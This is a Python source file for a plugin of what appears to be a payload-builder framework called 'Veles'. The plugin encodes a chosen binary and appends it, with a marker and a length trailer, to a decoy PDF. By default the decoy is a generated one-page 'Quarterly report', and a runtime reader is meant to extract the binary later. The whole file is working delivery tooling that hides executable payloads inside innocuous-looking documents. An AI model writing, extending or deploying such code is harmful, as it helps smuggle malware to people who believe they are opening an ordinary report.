import struct
from pathlib import Path

from buildtools import ROOT
from buildtools.console import BOLD, RESET
from buildtools.errors import VelesError
from buildtools.plugins import (
    Condition,
    ConfigConstraint,
    ConfigField,
    ConfigSchema,
    ConfigureContext,
    FieldUI,
    GeneratorPlan,
    Plugin,
    PluginPlan,
)

# Trailer appended after the PDF content; the runtime reader (src/pdf.c)
# locates the payload through this marker:
#   [encoded payload][marker][little-endian DWORD payload length]
MARKER = b"%%VELESPDF%%"


def instance_values(config) -> dict[str, bytes]:
    path = config.require("delivery.pdf.path", str)
    return {"delivery.pdf": struct.pack("256s", path.encode("utf-8")[:255] + b"\x00")}


def _decoy_pdf() -> bytes:
    stream = b"BT /F1 24 Tf 72 720 Td (Quarterly report) Tj ET"
    objects = (
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
        b"/Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>",
        b"<< /Length %d >>\nstream\n" % len(stream) + stream + b"\nendstream",
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    )
    out = bytearray(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for number, body in enumerate(objects, start=1):
        offsets.append(len(out))
        out += b"%d 0 obj\n" % number + body + b"\nendobj\n"
    xref = len(out)
    out += b"xref\n0 %d\n" % (len(objects) + 1)
    out += b"0000000000 65535 f \n"
    for offset in offsets:
        out += b"%010d 00000 n \n" % offset
    out += b"trailer\n<< /Size %d /Root 1 0 R >>\n" % (len(objects) + 1)
    out += b"startxref\n%d\n%%%%EOF\n" % xref
    return bytes(out)


def generate_pdf(ctx) -> None:
    payload_path = ctx.config.get("payload.path", Path)
    if payload_path is None:
        raise VelesError("payload.path is required by delivery.pdf")
    if not payload_path.is_absolute():
        payload_path = ROOT / payload_path
    if not payload_path.is_file():
        raise VelesError(f"payload does not exist: {payload_path}")

    original = payload_path.read_bytes()
    encoded = ctx.encode_pipeline(original)

    template = ctx.config.get("delivery.pdf.template", Path)
    if template is not None:
        if not template.is_absolute():
            template = ROOT / template
        if not template.is_file():
            raise VelesError(f"PDF template does not exist: {template}")
        decoy = template.read_bytes()
        if not decoy.startswith(b"%PDF"):
            raise VelesError(f"PDF template is not a PDF: {template}")
    else:
        decoy = _decoy_pdf()

    (pdf_output,) = ctx.outputs
    pdf_output.parent.mkdir(parents=True, exist_ok=True)
    pdf_output.write_bytes(decoy + encoded + MARKER + struct.pack("<I", len(encoded)))

    if ctx.verbosity >= 1:
        print(f"encoded payload: {len(original)} -> {len(encoded)} bytes")
        try:
            label = pdf_output.relative_to(ROOT)
        except ValueError:
            label = pdf_output
        print(f"generated PDF: {label}")
        print(f"{BOLD}ship this file to the runtime path:{RESET} {label}")


class PdfDeliveryPlugin(Plugin):
    def schema(self) -> ConfigSchema:
        return ConfigSchema(
            (
                ConfigField(
                    key="payload.path",
                    value_type=Path,
                    description="Payload binary to embed in the PDF",
                    cli_flag="payload-path",
                    ui=FieldUI(
                        label="Payload file",
                        format="payload-upload",
                        file_options_endpoint="/api/v1/payloads",
                    ),
                ),
                ConfigField(
                    key="delivery.pdf.path",
                    value_type=str,
                    description="Runtime path of the PDF to read the payload from",
                    default="payload.pdf",
                    ui=FieldUI(label="PDF path", placeholder="payload.pdf"),
                ),
                ConfigField(
                    key="delivery.pdf.template",
                    value_type=Path,
                    description="Optional decoy PDF to embed the payload into",
                    default=None,
                    ui=FieldUI(
                        label="PDF template", format="file-upload", accept=".pdf"
                    ),
                ),
            ),
            constraints=(
                ConfigConstraint(
                    kind="any-of",
                    paths=("payload.path",),
                    message="Choose the payload to embed.",
                    error_path="payload",
                    when=Condition("plugins.delivery", "equals", "pdf"),
                ),
            ),
        )

    def configure(self, ctx: ConfigureContext) -> PluginPlan:
        generator = GeneratorPlan(
            name="pdf-payload",
            outputs=(ctx.build_dir / "payload.pdf",),
            required_tools=(),
            run=generate_pdf,
        )
        return PluginPlan(instance_values=instance_values, generators=(generator,))


PLUGIN = PdfDeliveryPlugin()
